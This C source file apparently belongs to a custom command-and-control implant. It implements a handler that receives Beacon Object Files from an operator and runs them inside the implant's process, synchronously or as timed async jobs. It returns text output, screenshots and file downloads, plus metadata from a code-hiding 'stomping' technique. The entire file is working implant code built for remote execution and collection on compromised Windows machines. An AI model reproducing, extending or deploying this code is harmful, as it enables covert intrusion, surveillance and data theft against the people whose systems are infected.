/* beacon/src/Commands/Bof.c
 * CMD_BOF (0x20) - receive COFF object file + packed args, execute in-process.
 *
 * Task args wire format (v2 - async support):
 *   async_flag(1) | timeout_secs(4LE) | bof_size(4LE) | bof_bytes | user_args_size(4LE) | user_args
 *
 * Result format (compound - supports text + multiple media per BOF):
 *   [media_entry]...[0x00][text_len(4LE)][text]
 *
 * Each media entry is type-tagged:
 *   0x81: [0x81][note_len(4)][note][img_len(4)][img]   (screenshot)
 *   0x82: [0x82][name_len(4)][name][data_len(4)][data]  (download)
 *
 * If the BOF produced only text (no media), the result is raw text bytes
 * with no prefix tag - backwards compatible with the old format. */

#include "Nax.h"
#include "Common.h"
#include "Bof.h"

FUNC INT NaxCmdBof( PNAX_INSTANCE Nax, UINT32 taskId, const PBYTE args, UINT32 args_len,
                    PBYTE out, UINT32* out_len ) {
    if ( args_len < 13 || args == NULL ) return NAX_ERR_INVAL;

    /* ---- parse v2 prefix ---- */
    BYTE   asyncFlag   = args[0];
    UINT32 timeoutSecs = NaxR32( args + 1 );
    PBYTE  bofArgs     = args + 5;
    UINT32 bofArgsLen  = args_len - 5;

    /* ---- parse COFF + user args ---- */
    if ( bofArgsLen < 8 ) return NAX_ERR_INVAL;
    UINT32 bof_size       = NaxR32( bofArgs );
    if ( 4u + bof_size + 4u > bofArgsLen ) return NAX_ERR_WIRE;

    PBYTE  bof_data       = bofArgs + 4;
    UINT32 user_args_size = NaxR32( bofArgs + 4 + bof_size );
    PBYTE  user_args      = bofArgs + 4 + bof_size + 4;

    if ( 4u + bof_size + 4u + user_args_size > bofArgsLen ) return NAX_ERR_WIRE;

    /* ---- async path ---- */
    if ( asyncFlag ) {
        DWORD timeoutMs = timeoutSecs ? timeoutSecs * 1000u : 0;
        NAX_JOB* job = NaxJobCreate( Nax, taskId, bof_data, bof_size, user_args, user_args_size, timeoutMs );
        if ( !job ) return NAX_ERR_NOMEM;

        INT rc = NaxJobStart( Nax, job );
        if ( rc != NAX_OK ) {
            *out_len = 0;
            return rc;
        }

        *out_len = 0;
        return NAX_STATUS_ASYNC;
    }

    /* ---- sync path (existing logic) ---- */
    PBYTE ob = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, BOF_OUTPUT_CAP );
    if ( !ob ) return NAX_ERR_NOMEM;

    Nax->BofCtx.Buf       = ob;
    Nax->BofCtx.Len       = 0;
    Nax->BofCtx.Cap       = BOF_OUTPUT_CAP;
    Nax->BofCtx.MediaHead = NULL;

    INT ret = NaxBofExecute( Nax, bof_data, bof_size, user_args, user_args_size );

    BOOL has_text  = ( Nax->BofCtx.Len > 0 );
    BOOL has_media = ( Nax->BofCtx.MediaHead != NULL );

    /* Prepend 3-byte stomp metadata: [status][slot_idx][fail_reason] */
    UINT32 off = 0;
    if ( off + 3 <= *out_len ) {
        out[ off++ ] = Nax->BofCtx.Stomped;
        out[ off++ ] = Nax->BofCtx.StompSlot;
        out[ off++ ] = Nax->BofCtx.StompFail;
    }

    if ( has_media ) {
        Nax->BofCtx.MediaHead = NaxBofReverseMedia( Nax->BofCtx.MediaHead );

        for ( NAX_BOF_MEDIA* m = Nax->BofCtx.MediaHead; m; m = m->Next ) {
            if ( off + m->Len <= *out_len ) {
                MmCopy( out + off, m->Data, m->Len );
                off += m->Len;
            }
        }

        if ( has_text && off + 5u + Nax->BofCtx.Len <= *out_len ) {
            out[ off ] = 0x00;
            NaxW32( out + off + 1, Nax->BofCtx.Len );
            MmCopy( out + off + 5, Nax->BofCtx.Buf, Nax->BofCtx.Len );
            off += 5u + Nax->BofCtx.Len;
        }
        *out_len = off;
    } else if ( has_text ) {
        UINT32 copy = ( Nax->BofCtx.Len < *out_len - off ) ? Nax->BofCtx.Len : *out_len - off;
        MmCopy( out + off, Nax->BofCtx.Buf, copy );
        *out_len = off + copy;
    } else {
        *out_len = off;
    }

    NaxBofFreeMedia( Nax, Nax->BofCtx.MediaHead );
    Nax->BofCtx.MediaHead = NULL;

    Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, Nax->BofCtx.Buf );
    Nax->BofCtx.Buf = NULL;
    Nax->BofCtx.Len = 0;
    Nax->BofCtx.Cap = 0;

    return ret;
}
